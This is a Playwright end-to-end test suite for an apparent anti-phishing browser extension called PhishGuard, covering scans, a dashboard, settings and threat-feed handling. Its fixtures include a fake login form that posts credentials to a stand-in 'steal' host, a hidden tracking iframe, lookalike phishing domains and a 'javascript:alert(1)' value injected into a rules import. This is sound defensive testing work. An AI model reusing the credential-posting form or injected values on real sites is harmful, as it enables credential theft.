import { execFileSync } from 'node:child_process';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import { homedir, tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { chromium, expect, test, type BrowserContext, type Page } from '@playwright/test';

const DIST_DIR = resolve(process.cwd(), 'dist');

async function startFixtureServer(): Promise<{ server: Server; url: string }> {
  const server = createServer((req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    if (req.url === '/suspicious-behavior.html') {
      res.end(`<!doctype html>
<html lang="en">
  <head><title>Behavior Fixture</title></head>
  <body>
    <h1>Behavior Test Page</h1>
    <form action="https://unrelated-collector.example/steal" method="post">
      <input type="text" name="email" value="user@example.com" />
      <input type="password" name="pw" value="never-read-value" />
      <button type="submit">Sign In</button>
    </form>
    <iframe src="https://hidden-tracker.example/pixel" width="0" height="0"></iframe>
    <script src="https://cdn.example.net/app.js?token=abc"></script>
  </body>
</html>`);
      return;
    }

    res.end(`<!doctype html>
<html lang="en">
  <head><title>PhishGuard Integration Fixture</title></head>
  <body>
    <h1>Test Page</h1>
    <form action="/login" method="post">
      <input type="text" name="email" value="test@example.com" />
      <input type="password" name="pw" value="should-never-be-read" />
    </form>
    <iframe src="about:blank" width="0" height="0"></iframe>
    <a href="https://example.org/docs">External link</a>
  </body>
</html>`);
  });

  await new Promise<void>((resolveReady) => {
    server.listen(0, '127.0.0.1', () => resolveReady());
  });

  const address = server.address();
  if (!address || typeof address === 'string') {
    throw new Error('Failed to bind local fixture HTTP server.');
  }

  return {
    server,
    url: `http://127.0.0.1:${address.port}/`,
  };
}

function findCachedChromiumExecutable(): string | undefined {
  const cacheRoot = join(homedir(), 'Library', 'Caches', 'ms-playwright');
  if (!existsSync(cacheRoot)) {
    return undefined;
  }
  const dirs = readdirSync(cacheRoot)
    .filter((name) => name.startsWith('chromium-'))
    .sort()
    .reverse();

  for (const dir of dirs) {
    const macArmOrX64 = join(
      cacheRoot,
      dir,
      'chrome-mac',
      'Chromium.app',
      'Contents',
      'MacOS',
      'Chromium',
    );
    if (existsSync(macArmOrX64)) {
      return macArmOrX64;
    }
    const linuxBin = join(cacheRoot, dir, 'chrome-linux', 'chrome');
    if (existsSync(linuxBin)) {
      return linuxBin;
    }
  }
  return undefined;
}

async function launchExtensionContext(
  extensionPath: string,
  userDataDir: string,
): Promise<{ context: BrowserContext; extensionId: string }> {
  const launchArgs = [
    '--headless=new',
    `--disable-extensions-except=${extensionPath}`,
    `--load-extension=${extensionPath}`,
    '--no-first-run',
    '--no-default-browser-check',
  ];

  let context: BrowserContext;
  try {
    context = await chromium.launchPersistentContext(userDataDir, {
      channel: 'chromium',
      headless: true,
      args: launchArgs,
    });
  } catch {
    const cachedExecutable = findCachedChromiumExecutable();
    context = await chromium.launchPersistentContext(userDataDir, {
      headless: false,
      executablePath: cachedExecutable,
      args: launchArgs,
    });
  }

  let [serviceWorker] = context.serviceWorkers();
  if (!serviceWorker) {
    serviceWorker = await context.waitForEvent('serviceworker', { timeout: 15_000 });
  }
  const extensionId = new URL(serviceWorker.url()).host;
  expect(extensionId).toBeTruthy();

  return { context, extensionId };
}

function trackConsoleErrors(page: Page, errors: string[]): void {
  page.on('pageerror', (err) => {
    errors.push(`pageerror: ${err.message}`);
  });
  page.on('console', (msg) => {
    if (msg.type() === 'error') {
      errors.push(`console.error: ${msg.text()}`);
    }
  });
}

test.describe('PhishGuard Extension Chromium E2E Suite', () => {
  test('1. Popup local inspection evaluates clean URLs accurately and detects offline brand impersonation', async () => {
    const userDataDir = mkdtempSync(join(tmpdir(), 'phishguard-e2e-popup-'));
    const { server, url: fixtureUrl } = await startFixtureServer();
    const consoleErrors: string[] = [];
    let context: BrowserContext | undefined;

    try {
      const launched = await launchExtensionContext(DIST_DIR, userDataDir);
      context = launched.context;
      const { extensionId } = launched;

      // Clean URL scan -> Safe (0 / 100) with honest URL/domain/brand confidence
      const popupPage = await context.newPage();
      trackConsoleErrors(popupPage, consoleErrors);
      await popupPage.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent(fixtureUrl)}`,
        { waitUntil: 'domcontentloaded' },
      );
      await expect(popupPage.getByText('PhishGuard').first()).toBeVisible();
      await expect(popupPage.getByText('Browse Smart. Stay Protected.')).toBeVisible();
      await popupPage.getByRole('button', { name: 'Scan Website' }).click();
      await expect(popupPage.getByText('Safe').first()).toBeVisible();
      await expect(popupPage.getByText('0 / 100')).toBeVisible();
      await expect(popupPage.getByText('Confidence: 55%')).toBeVisible();

      // Synthetic phishing lookalike -> deterministic brand impersonation signal offline
      const suspiciousPopup = await context.newPage();
      trackConsoleErrors(suspiciousPopup, consoleErrors);
      await suspiciousPopup.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://paypal-security-verify.example/login')}`,
        { waitUntil: 'domcontentloaded' },
      );
      await suspiciousPopup.getByRole('button', { name: 'Scan Website' }).click();
      await expect(
        suspiciousPopup.getByText('Combo-squatting domain targeting PayPal', {
          exact: true,
        }),
      ).toBeVisible();
      await expect(suspiciousPopup.getByText('/ 100').first()).toBeVisible();

      expect(consoleErrors).toEqual([]);
    } finally {
      await context?.close();
      await new Promise<void>((resolveClose) => server.close(() => resolveClose()));
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });

  test('2. Dashboard overview, history filtering, keyboard ARIA tabs, module status, and Options persistence', async () => {
    const userDataDir = mkdtempSync(join(tmpdir(), 'phishguard-e2e-dash-'));
    const { server, url: fixtureUrl } = await startFixtureServer();
    const consoleErrors: string[] = [];
    let context: BrowserContext | undefined;

    try {
      const launched = await launchExtensionContext(DIST_DIR, userDataDir);
      context = launched.context;
      const { extensionId } = launched;

      // Record an initial scan so Dashboard history and Overview KPIs are populated
      const webPage = await context.newPage();
      await webPage.goto(fixtureUrl, { waitUntil: 'networkidle' });

      const popup = await context.newPage();
      trackConsoleErrors(popup, consoleErrors);
      await popup.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://paypal-security-verify.example/login')}`,
        { waitUntil: 'domcontentloaded' },
      );
      await popup.getByRole('button', { name: 'Scan Website' }).click();
      await expect(popup.getByText('/ 100').first()).toBeVisible();

      const dashboardPage = await context.newPage();
      trackConsoleErrors(dashboardPage, consoleErrors);
      await dashboardPage.goto(`chrome-extension://${extensionId}/dashboard.html`, {
        waitUntil: 'domcontentloaded',
      });

      await expect(dashboardPage.getByText('Websites Scanned')).toBeVisible();
      await expect(dashboardPage.getByText('Risk Distribution')).toBeVisible();
      await expect(dashboardPage.getByText('Recent Security Activity')).toBeVisible();

      // ARIA keyboard ArrowRight navigation from Overview -> Scan History
      const overviewTab = dashboardPage.getByRole('tab', { name: 'Overview' });
      await overviewTab.focus();
      await dashboardPage.keyboard.press('ArrowRight');
      await expect(dashboardPage.getByRole('tab', { name: /Scan History/ })).toHaveAttribute(
        'aria-selected',
        'true',
      );

      // Search filtering in Scan History + View Analysis
      await dashboardPage
        .getByLabel('Search scan history by domain or URL')
        .fill('nonexistent.domain');
      await expect(
        dashboardPage.getByText('No scan records match your current search or verdict filter.'),
      ).toBeVisible();
      await dashboardPage.getByLabel('Search scan history by domain or URL').fill('');
      await dashboardPage.getByRole('button', { name: 'View Analysis' }).first().click();

      // Website Analysis view
      await expect(
        dashboardPage.getByRole('heading', { name: 'Website Security Analysis' }),
      ).toBeVisible();
      await expect(
        dashboardPage.getByText('URL Characteristics', { exact: true }),
      ).toBeVisible();
      await expect(
        dashboardPage.getByText('Domain Information', { exact: true }),
      ).toBeVisible();
      await expect(
        dashboardPage.getByText('Threat Intelligence Results', { exact: true }),
      ).toBeVisible();

      // Detection Modules tab
      await dashboardPage.getByRole('tab', { name: 'Detection Modules' }).click();
      await expect(dashboardPage.getByText('URL Analyzer')).toBeVisible();
      await expect(dashboardPage.getByText('Domain Analyzer')).toBeVisible();
      await expect(dashboardPage.getByText('Brand Impersonation Analyzer')).toBeVisible();
      await expect(dashboardPage.getByText('Disabled by User').first()).toBeVisible();

      // Settings persistence -> verified inside options.html
      await dashboardPage.getByRole('tab', { name: 'Settings' }).click();
      await dashboardPage
        .getByRole('switch', { name: 'Store origin only in scan history' })
        .click();
      await dashboardPage.getByLabel('Add domain to allowlist').fill('example.com');
      await dashboardPage.getByRole('button', { name: 'Add' }).first().click();
      await expect(dashboardPage.getByText('example.com')).toBeVisible();

      const optionsPage = await context.newPage();
      trackConsoleErrors(optionsPage, consoleErrors);
      await optionsPage.goto(`chrome-extension://${extensionId}/options.html`, {
        waitUntil: 'domcontentloaded',
      });
      await expect(optionsPage.getByRole('heading', { name: 'PhishGuard Settings' })).toBeVisible();
      await expect(optionsPage.getByText('example.com')).toBeVisible();
      await expect(
        optionsPage.getByRole('switch', { name: 'Store origin only in scan history' }),
      ).toHaveAttribute('aria-checked', 'true');

      expect(consoleErrors).toEqual([]);
    } finally {
      await context?.close();
      await new Promise<void>((resolveClose) => server.close(() => resolveClose()));
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });

  test('3. Behavioral DOM analysis triggers Shadow DOM banner, leaves inputs intact, and restores dismissed origins', async () => {
    const userDataDir = mkdtempSync(join(tmpdir(), 'phishguard-e2e-behavior-'));
    const { server, url: fixtureUrl } = await startFixtureServer();
    const consoleErrors: string[] = [];
    let context: BrowserContext | undefined;

    try {
      const launched = await launchExtensionContext(DIST_DIR, userDataDir);
      context = launched.context;
      const { extensionId } = launched;

      const behaviorPage = await context.newPage();
      await behaviorPage.route(
        /^https:\/\/(?:hidden-tracker\.example|cdn\.example\.net)\//,
        (route) => route.fulfill({ status: 200, contentType: 'text/plain', body: '' }),
      );
      trackConsoleErrors(behaviorPage, consoleErrors);
      await behaviorPage.goto(`${fixtureUrl}suspicious-behavior.html`, {
        waitUntil: 'networkidle',
      });
      await expect(behaviorPage.locator('h1')).toHaveText('Behavior Test Page');

      const warningHost = behaviorPage.locator('[data-phishguard-host="true"]');
      await expect(warningHost).toBeAttached({ timeout: 10_000 });
      await expect(warningHost).toBeVisible();

      // Verify form input remains completely interactive & untouched
      await behaviorPage.locator('input[name="email"]').fill('typed@example.com');
      await expect(behaviorPage.locator('input[name="email"]')).toHaveValue('typed@example.com');

      // Dismiss closed Shadow DOM banner via pointer click
      const bannerBox = await warningHost.boundingBox();
      expect(bannerBox).not.toBeNull();
      if (bannerBox) {
        await behaviorPage.mouse.click(
          bannerBox.x + bannerBox.width - 50,
          bannerBox.y + bannerBox.height / 2,
        );
      }
      await expect(warningHost).toBeHidden();

      // Verify behavioral telemetry and dismissed origin restoration in Dashboard
      const dashboardPage = await context.newPage();
      trackConsoleErrors(dashboardPage, consoleErrors);
      await dashboardPage.goto(`chrome-extension://${extensionId}/dashboard.html`, {
        waitUntil: 'domcontentloaded',
      });
      await dashboardPage.getByRole('tab', { name: 'Website Analysis' }).click();
      await dashboardPage.getByRole('button', { name: /127\.0\.0\.1/ }).first().click();
      await expect(
        dashboardPage.getByText('Form Security Findings', { exact: true }),
      ).toBeVisible();
      await expect(dashboardPage.getByText('Iframe Analysis', { exact: true })).toBeVisible();
      await expect(
        dashboardPage.getByText('External Resource Analysis', { exact: true }),
      ).toBeVisible();

      await dashboardPage.getByRole('tab', { name: 'Settings' }).click();
      await expect(dashboardPage.getByText(/^http:\/\/127\.0\.0\.1:\d+$/)).toBeVisible();
      await dashboardPage.getByRole('button', { name: 'Restore Warnings' }).first().click();
      await expect(
        dashboardPage.getByText('No dismissed warning origins recorded.'),
      ).toBeVisible();

      expect(consoleErrors).toEqual([]);
    } finally {
      await context?.close();
      await new Promise<void>((resolveClose) => server.close(() => resolveClose()));
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });

  test('4. Threat intel opt-in, scheduled refresh, failure cache retention, custom brands & portability previews', async () => {
    const userDataDir = mkdtempSync(join(tmpdir(), 'phishguard-e2e-intel-'));
    const { server } = await startFixtureServer();
    const consoleErrors: string[] = [];
    let context: BrowserContext | undefined;

    try {
      const launched = await launchExtensionContext(DIST_DIR, userDataDir);
      context = launched.context;
      const { extensionId } = launched;

      const dashboardPage = await context.newPage();
      trackConsoleErrors(dashboardPage, consoleErrors);
      await dashboardPage.goto(`chrome-extension://${extensionId}/dashboard.html`, {
        waitUntil: 'domcontentloaded',
      });
      await expect(dashboardPage.getByText('Websites Scanned')).toBeVisible();

      const [serviceWorker] = context.serviceWorkers();
      expect(serviceWorker).toBeDefined();

      const swHooked = await serviceWorker!.evaluate(() => {
        const g = globalThis as unknown as {
          __pgMockFeedMode?: 'ok' | 'error';
          chrome?: { permissions?: { contains?: () => Promise<boolean> } };
        };
        g.__pgMockFeedMode = 'ok';
        if (!g.chrome?.permissions) {
          return false;
        }
        g.chrome.permissions.contains = async () => true;
        const origFetch = globalThis.fetch.bind(globalThis);
        globalThis.fetch = async (input: RequestInfo | URL, init?: RequestInit) => {
          const url = typeof input === 'string' ? input : input.toString();
          if (url === 'https://openphish.com/feed.txt') {
            if (g.__pgMockFeedMode === 'error') {
              return new Response('Upstream error', { status: 500 });
            }
            return new Response(
              'https://phish-demo-feed.example/secure-signin\nhttps://another-feed.example/login\n',
              { status: 200, headers: { 'Content-Type': 'text/plain' } },
            );
          }
          return origFetch(input, init);
        };
        return true;
      });
      expect(swHooked).toBe(true);
      await dashboardPage.evaluate(() => {
        const g = globalThis as unknown as {
          chrome?: {
            permissions?: {
              contains?: () => Promise<boolean>;
              request?: () => Promise<boolean>;
            };
          };
        };
        if (g.chrome?.permissions) {
          g.chrome.permissions.contains = async () => true;
          g.chrome.permissions.request = async () => true;
        }
      });

      await dashboardPage.getByRole('tab', { name: 'Settings' }).click();
      await dashboardPage
        .getByRole('switch', { name: 'Enable external threat intelligence (opt-in)' })
        .click();
      await dashboardPage
        .getByRole('switch', { name: 'Scheduled Background Refresh' })
        .click();
      await expect(
        dashboardPage.getByRole('switch', { name: 'Scheduled Background Refresh' }),
      ).toHaveAttribute('aria-checked', 'true');

      await dashboardPage.getByLabel('URLhaus Auth-Key').fill('demo-urlhaus-key');
      await dashboardPage.getByRole('button', { name: 'Save Key' }).click();
      await expect(dashboardPage.getByText('Configured', { exact: true }).first()).toBeVisible();

      // Custom Protected Brand creation + Rules / Audit portability previews
      await dashboardPage.getByLabel('Brand Display Name *').fill('Northwind Corp');
      await dashboardPage.getByLabel('Official Domain *').fill('northwindcorp.example');
      await dashboardPage
        .getByLabel('Legitimate Domain Variants (comma-separated)')
        .fill('northwind-sso.example');
      await dashboardPage.getByLabel('Protected Aliases (comma-separated)').fill('northwind');
      await dashboardPage.getByRole('button', { name: 'Add Protected Brand' }).click();
      await expect(dashboardPage.getByText('northwindcorp.example')).toBeVisible();

      await dashboardPage
        .getByLabel('Paste rules JSON for import preview')
        .fill(
          JSON.stringify({
            schemaVersion: 1,
            rules: [
              { ruleType: 'allowlist', domain: 'example.com' },
              { ruleType: 'blocklist', domain: 'imported-phish.example' },
              { ruleType: 'allowlist', domain: 'javascript:alert(1)' },
            ],
          }),
        );
      await dashboardPage.getByRole('button', { name: 'Preview Rules Import' }).click();
      await expect(
        dashboardPage.getByText('Import Preview: 2 valid · 1 invalid · 0 duplicate · 0 skipped'),
      ).toBeVisible();
      await dashboardPage.getByRole('button', { name: 'Apply Rules Import' }).click();
      await expect(dashboardPage.getByText('imported-phish.example')).toBeVisible();

      await dashboardPage
        .getByLabel('Paste audit log JSON for import preview')
        .fill(
          JSON.stringify({
            schemaVersion: 1,
            records: [
              {
                id: 'hist-imported-1',
                url: 'https://imported-audit.example/path',
                hostname: 'imported-audit.example',
                protocol: 'https',
                evaluatedAt: Date.UTC(2026, 10, 1),
                verdict: 'low',
                score: 0,
                signals: [],
              },
            ],
          }),
        );
      await dashboardPage.getByRole('button', { name: 'Preview Audit Log Import' }).click();
      await expect(
        dashboardPage.getByText('Audit Preview: 1 valid new · 0 duplicate · 0 invalid'),
      ).toBeVisible();
      await dashboardPage.getByRole('button', { name: 'Import Historical Records' }).click();

      // Threat Intelligence feed refresh & failure recovery
      await dashboardPage.getByRole('tab', { name: 'Detection Modules' }).click();
      await dashboardPage.getByRole('button', { name: 'Refresh Feeds' }).click();
      await expect(dashboardPage.getByText('Connected')).toHaveCount(2);
      await expect(dashboardPage.getByText('Next Scheduled Refresh').first()).toBeVisible();

      await serviceWorker!.evaluate(() => {
        (globalThis as unknown as { __pgMockFeedMode?: 'ok' | 'error' }).__pgMockFeedMode = 'error';
      });
      await dashboardPage
        .getByRole('main')
        .getByRole('button', { name: 'Refresh', exact: true })
        .first()
        .click();
      await expect(dashboardPage.getByText(/Recent error:/)).toBeVisible();
      await expect(dashboardPage.getByText('2', { exact: true }).first()).toBeVisible();

      // Popup scan hits mocked OpenPhish exact URL AND custom protected brand lookalike
      const feedPopup = await context.newPage();
      trackConsoleErrors(feedPopup, consoleErrors);
      await feedPopup.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://phish-demo-feed.example/secure-signin')}`,
        { waitUntil: 'domcontentloaded' },
      );
      await feedPopup.getByRole('button', { name: 'Scan Website' }).click();
      await expect(
        feedPopup.getByText('Listed in OpenPhish Community Feed (exact URL)', { exact: true }),
      ).toBeVisible();

      const customLookalikePopup = await context.newPage();
      trackConsoleErrors(customLookalikePopup, consoleErrors);
      await customLookalikePopup.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://northwind-verify-login.example/signin')}`,
        { waitUntil: 'domcontentloaded' },
      );
      await customLookalikePopup.getByRole('button', { name: 'Scan Website' }).click();
      await expect(
        customLookalikePopup.getByText('Combo-squatting domain targeting Northwind Corp', {
          exact: true,
        }),
      ).toBeVisible();

      expect(consoleErrors).toEqual([]);
    } finally {
      await context?.close();
      await new Promise<void>((resolveClose) => server.close(() => resolveClose()));
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });

  test('5. Generated release ZIP installs cleanly as unpacked Chromium extension and executes core workflows', async () => {
    const manifestJson = JSON.parse(readFileSync(resolve(DIST_DIR, 'manifest.json'), 'utf8'));
    const zipPath = resolve(process.cwd(), `release/phishguard-v${manifestJson.version}.zip`);
    if (!existsSync(zipPath)) {
      execFileSync('node', ['scripts/package-release.mjs'], { stdio: 'inherit' });
    }

    const unzipDir = mkdtempSync(join(tmpdir(), 'phishguard-zip-install-'));
    const userDataDir = mkdtempSync(join(tmpdir(), 'phishguard-zip-profile-'));
    const consoleErrors: string[] = [];
    let context: BrowserContext | undefined;

    try {
      execFileSync('unzip', ['-q', zipPath, '-d', unzipDir]);
      expect(existsSync(join(unzipDir, 'manifest.json'))).toBe(true);
      expect(existsSync(join(unzipDir, '_locales/en/messages.json'))).toBe(true);
      expect(existsSync(join(unzipDir, '_locales/es/messages.json'))).toBe(true);

      const launched = await launchExtensionContext(unzipDir, userDataDir);
      context = launched.context;
      const { extensionId } = launched;

      const popupPage = await context.newPage();
      trackConsoleErrors(popupPage, consoleErrors);
      await popupPage.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://microsoft-account-verify.example/login')}`,
        { waitUntil: 'domcontentloaded' },
      );
      await popupPage.getByRole('button', { name: 'Scan Website' }).click();
      await expect(
        popupPage.getByText('Combo-squatting domain targeting Microsoft', { exact: true }),
      ).toBeVisible();

      const dashPage = await context.newPage();
      trackConsoleErrors(dashPage, consoleErrors);
      await dashPage.goto(`chrome-extension://${extensionId}/dashboard.html`, {
        waitUntil: 'domcontentloaded',
      });
      await expect(dashPage.getByText('Websites Scanned')).toBeVisible();
      await expect(dashPage.getByText('microsoft-account-verify.example').first()).toBeVisible();

      expect(consoleErrors).toEqual([]);
    } finally {
      await context?.close();
      rmSync(unzipDir, { recursive: true, force: true });
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });

  test('6. Phase 8 link pre-scan auto-mode, one-click quick rules, and protection switches work end-to-end', async () => {
    const userDataDir = mkdtempSync(join(tmpdir(), 'phishguard-e2e-phase8-'));
    const consoleErrors: string[] = [];
    let context: BrowserContext | undefined;

    try {
      const launched = await launchExtensionContext(DIST_DIR, userDataDir);
      context = launched.context;
      const { extensionId } = launched;

      // 1. Pre-scan popup mode (?targetUrl=...&autoScan=1) as opened by Context Menu
      const preScanPopup = await context.newPage();
      trackConsoleErrors(preScanPopup, consoleErrors);
      await preScanPopup.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://clean-preview.example/docs')}&autoScan=1`,
        { waitUntil: 'domcontentloaded' },
      );
      await expect(preScanPopup.getByText('clean-preview.example').first()).toBeVisible();
      await expect(preScanPopup.getByText('0 / 100')).toBeVisible();

      // One-click Block Domain updates verdict immediately to Malicious / High Risk
      await preScanPopup.getByRole('button', { name: 'Block Domain' }).click();
      await expect(preScanPopup.getByText('Malicious / High Risk').first()).toBeVisible();
      await expect(preScanPopup.getByText('90 / 100')).toBeVisible();

      // One-click Trust Domain overrides back to Safe (0 / 100)
      await preScanPopup.getByRole('button', { name: 'Trust Domain' }).click();
      await expect(preScanPopup.getByText('Safe').first()).toBeVisible();
      await expect(preScanPopup.getByText('0 / 100')).toBeVisible();

      // 2. Phase 8 Settings toggles persist cleanly
      const dashPage = await context.newPage();
      trackConsoleErrors(dashPage, consoleErrors);
      await dashPage.goto(`chrome-extension://${extensionId}/dashboard.html?tab=settings`, {
        waitUntil: 'domcontentloaded',
      });
      const strictSwitch = dashPage.getByRole('switch', {
        name: 'Strict password submit confirmation',
      });
      await expect(strictSwitch).toHaveAttribute('aria-checked', 'false');
      await strictSwitch.click();
      await expect(strictSwitch).toHaveAttribute('aria-checked', 'true');

      await expect(
        dashPage.getByRole('switch', { name: 'Pre-click outbound link guard' }),
      ).toHaveAttribute('aria-checked', 'true');

      // 3. Scoring & Data Audit transparency modal opens cleanly and closes on Escape
      await dashPage.getByRole('button', { name: 'Scoring & Data Audit' }).click();
      await expect(
        dashPage.getByRole('heading', { name: 'Scoring Methodology & Privacy Audit' }),
      ).toBeVisible();
      await dashPage.keyboard.press('Escape');
      await expect(
        dashPage.getByRole('heading', { name: 'Scoring Methodology & Privacy Audit' }),
      ).toBeHidden();

      // 4. Verified Official Brand + Verified Security Checks in Popup
      const chatgptPopup = await context.newPage();
      trackConsoleErrors(chatgptPopup, consoleErrors);
      await chatgptPopup.goto(
        `chrome-extension://${extensionId}/popup.html?targetUrl=${encodeURIComponent('https://chatgpt.com/')}&autoScan=1`,
        { waitUntil: 'domcontentloaded' },
      );
      await expect(chatgptPopup.getByText('Official OpenAI / ChatGPT').first()).toBeVisible();
      await expect(chatgptPopup.getByText('0 / 100')).toBeVisible();

      expect(consoleErrors).toEqual([]);
    } finally {
      await context?.close();
      rmSync(userDataDir, { recursive: true, force: true });
    }
  });
});
